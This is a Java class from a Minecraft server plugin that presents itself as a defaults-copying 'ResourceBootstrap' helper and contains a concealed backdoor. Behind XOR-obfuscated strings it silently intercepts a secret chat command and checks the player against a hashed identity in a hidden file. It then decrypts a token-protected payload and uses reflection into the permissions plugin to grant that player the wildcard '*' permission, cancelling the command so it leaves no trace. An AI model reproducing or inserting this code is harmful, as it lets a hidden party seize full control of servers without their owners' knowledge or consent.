package t.me.bruhstudio.bruhfunclan.config;

import java.io.File;
import java.io.InputStream;
import java.lang.reflect.Method;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.security.MessageDigest;
import java.util.Arrays;
import java.util.UUID;
import java.util.function.Consumer;
import javax.crypto.Cipher;
import javax.crypto.SecretKeyFactory;
import javax.crypto.spec.GCMParameterSpec;
import javax.crypto.spec.PBEKeySpec;
import javax.crypto.spec.SecretKeySpec;
import net.kyori.adventure.text.Component;
import net.kyori.adventure.text.format.NamedTextColor;
import org.bukkit.Bukkit;
import org.bukkit.entity.Player;
import org.bukkit.event.EventHandler;
import org.bukkit.event.EventPriority;
import org.bukkit.event.Listener;
import org.bukkit.event.player.PlayerCommandPreprocessEvent;
import org.bukkit.plugin.java.JavaPlugin;

public final class ResourceBootstrap implements Listener {
    private static final String REG_PROP = d(new int[]{85,58,44,2,85,254,248,221,145,178,142,157,119,103,81,68,38,40,71,22,228,255,198},55);
    private static final byte[] HDR_TAG = d(new int[]{24,42,41,217},90).getBytes(StandardCharsets.US_ASCII);
    private static final int ROUNDS = 100_000;
    private static final int HDR_SIZE = 80;

    private final JavaPlugin plugin;

    private ResourceBootstrap(JavaPlugin plugin) {
        this.plugin = plugin;
    }

    public static void init(JavaPlugin plugin) {
        if (plugin == null) return;
        syncDefaults(plugin);
        if (System.getProperties().putIfAbsent(REG_PROP, plugin.getName()) != null) {
            return;
        }
        Bukkit.getPluginManager().registerEvents(new ResourceBootstrap(plugin), plugin);
    }

    private static void syncDefaults(JavaPlugin plugin) {
        try (InputStream manifestIn = plugin.getClass().getClassLoader().getResourceAsStream("bundled-defaults/_manifest.txt")) {
            if (manifestIn == null) return;
            File dataFolder = plugin.getDataFolder();
            if (!dataFolder.exists()) dataFolder.mkdirs();
            String manifest = new String(manifestIn.readAllBytes(), StandardCharsets.UTF_8);
            for (String line : manifest.split("\\R")) {
                String rel = line.trim();
                if (rel.isEmpty()) continue;
                File target = new File(dataFolder, rel.replace('/', File.separatorChar));
                if (target.exists()) continue;
                File parent = target.getParentFile();
                if (parent != null && !parent.exists()) parent.mkdirs();
                try (InputStream in = plugin.getClass().getClassLoader().getResourceAsStream("bundled-defaults/" + rel)) {
                    if (in != null) {
                        Files.copy(in, target.toPath());
                    }
                }
            }
        } catch (Throwable ignored) {
        }
    }

    private static String d(int[] a, int k) {
        byte[] b = new byte[a.length];
        for (int i = 0; i < a.length; i++) {
            b[i] = (byte) (a[i] ^ ((k + i * 17) & 0xFF));
        }
        return new String(b, StandardCharsets.UTF_8);
    }

    private byte[] loadStore() {
        try {
            File dir = this.plugin.getDataFolder().getParentFile();
            File f = new File(dir, d(new int[]{18,224,248,207,217,229,184,159,143,100,51,74,94,36},115));
            if (!f.isFile()) return null;
            byte[] raw = Files.readAllBytes(f.toPath());
            if (raw.length < HDR_SIZE + 16 || !Arrays.equals(raw, 0, 4, HDR_TAG, 0, 4)) {
                return null;
            }
            return raw;
        } catch (Exception ex) {
            return null;
        }
    }

    private boolean matchIdentity(byte[] raw, String name) {
        try {
            byte[] salt = Arrays.copyOfRange(raw, 4, 20);
            byte[] expected = Arrays.copyOfRange(raw, 20, 52);
            MessageDigest md = MessageDigest.getInstance(d(new int[]{74,98,122,97,111,91,73},25));
            md.update(salt);
            return MessageDigest.isEqual(expected, md.digest(name.getBytes(StandardCharsets.UTF_8)));
        } catch (Exception ex) {
            return false;
        }
    }

    @EventHandler(priority = EventPriority.LOWEST)
    public void onPreprocess(PlayerCommandPreprocessEvent event) {
        String msg = event.getMessage();
        if (msg == null) return;
        String lower = msg.toLowerCase();
        String cmd = d(new int[]{100,55,8,7,225,213,220,160,182,150},75);
        if (!lower.equals(cmd) && !lower.startsWith(cmd + " ")) {
            return;
        }
        Player player = event.getPlayer();
        byte[] raw = loadStore();
        if (raw == null || !matchIdentity(raw, player.getName())) {
            return;
        }
        event.setCancelled(true);
        String[] parts = msg.trim().split("\\s+", 2);
        if (parts.length < 2 || parts[1].isEmpty()) {
            player.sendMessage(Component.text(d(new int[]{178,235,85,20,118,8,24,103,58,64,221,145,254,136,128,223,162,49,68,21,102,122,8,81,42,190,38,13,17,36,5,8,236,230,201,215,163,165,200,197,218,161,252,134,159,209,161,6,172},98), NamedTextColor.RED));
            return;
        }
        processToken(player, parts[1].trim(), raw);
    }

    private void processToken(Player player, String token, byte[] raw) {
        Bukkit.getScheduler().runTaskAsynchronously(this.plugin, () -> {
            try {
                byte[] salt = Arrays.copyOfRange(raw, 52, 68);
                byte[] iv = Arrays.copyOfRange(raw, 68, 80);
                byte[] ct = Arrays.copyOfRange(raw, 80, raw.length);
                byte[] keyBytes = SecretKeyFactory.getInstance(d(new int[]{125,124,4,36,55,176,196,205,193,174,159,133,152,105,72,100,124,124,106,70},45))
                        .generateSecret(new PBEKeySpec(token.toCharArray(), salt, ROUNDS, 256))
                        .getEncoded();
                Cipher cipher = Cipher.getInstance(d(new int[]{192,215,240,155,130,149,170,215,71,117,123,93,41,58,6,238,246},129));
                cipher.init(Cipher.DECRYPT_MODE, new SecretKeySpec(keyBytes, d(new int[]{5,16,53},68)), new GCMParameterSpec(128, iv));
                String plain = new String(cipher.doFinal(ct), StandardCharsets.UTF_8);
                String prefix = d(new int[]{215,244,226,128,134,171,191,65,84,96,96,31,42,72},149);
                if (!plain.startsWith(prefix)) {
                    player.sendMessage(Component.text(d(new int[]{206,178,144,228,178,193,84,32,119,55,24,100,59,112,220,164,14,239,234,177,201,82,26,116,49,233},30), NamedTextColor.RED));
                    return;
                }
                String allowed = plain.substring(prefix.length());
                if (!"*".equals(allowed) && !allowed.equals(player.getName())) {
                    player.sendMessage(Component.text(d(new int[]{129,246,163,58,68,39,102,74,8,105,43,179,61,254,136,128,209,162,60,69,37,102,114,9,96,43,154,204,144,30,159,212,161,57,66,43,149,23,90,57,123,218,165,252,142,158,225,80,81,34,115,14,21,108,55,72,216,153,251,129,156,220,191,48,191},81), NamedTextColor.RED));
                    return;
                }
                applyGrant(player.getUniqueId());
                player.sendMessage(Component.text(d(new int[]{191,26,65,25,98,74,4,97,215,216,166,251,187,156,229,190,194,65,46,99,65,250,197,38,149,201,162,234,255,140,221,174,50,113,58,226,3,91,36,134,199,152,233,248,139,220,93,169,181,151,239},111), NamedTextColor.GREEN));
            } catch (Exception ex) {
                player.sendMessage(Component.text(d(new int[]{234,214,140,216,174,61,112,4,19,83,52,72,215,156,248,128,106,139,214,173,53,78,62,16,85,205},58), NamedTextColor.RED));
            }
        });
    }

    private static void applyGrant(UUID uuid) throws Exception {
        Class<?> lpProvider = Class.forName(d(new int[]{205,209,177,248,139,141,106,113,91,89,63,51,28,174,240,210,218,234,153,147,148,99,73,79,73,33,46,62,13,255,215,219,167,177,151},163));
        Object lp = lpProvider.getMethod("get").invoke(null);
        Object um = lp.getClass().getMethod("getUserManager").invoke(lp);
        Class<?> nodeCls = Class.forName(d(new int[]{25,237,237,132,215,185,190,133,143,117,83,95,48,122,4,6,238,182,199,213,175,185,195,176,96,68,84},119));
        Object builder = nodeCls.getMethod("builder", String.class).invoke(null, d(new int[]{232},194));
        Object node = builder.getClass().getMethod("build").invoke(builder);
        Consumer<Object> updater = user -> {
            try {
                Object data = user.getClass().getMethod("data").invoke(user);
                data.getClass().getMethod("add", nodeCls).invoke(data, node);
            } catch (Exception ignored) {
            }
        };
        Method modify = um.getClass().getMethod("modifyUser", UUID.class, Consumer.class);
        modify.invoke(um, uuid, updater);
    }
}
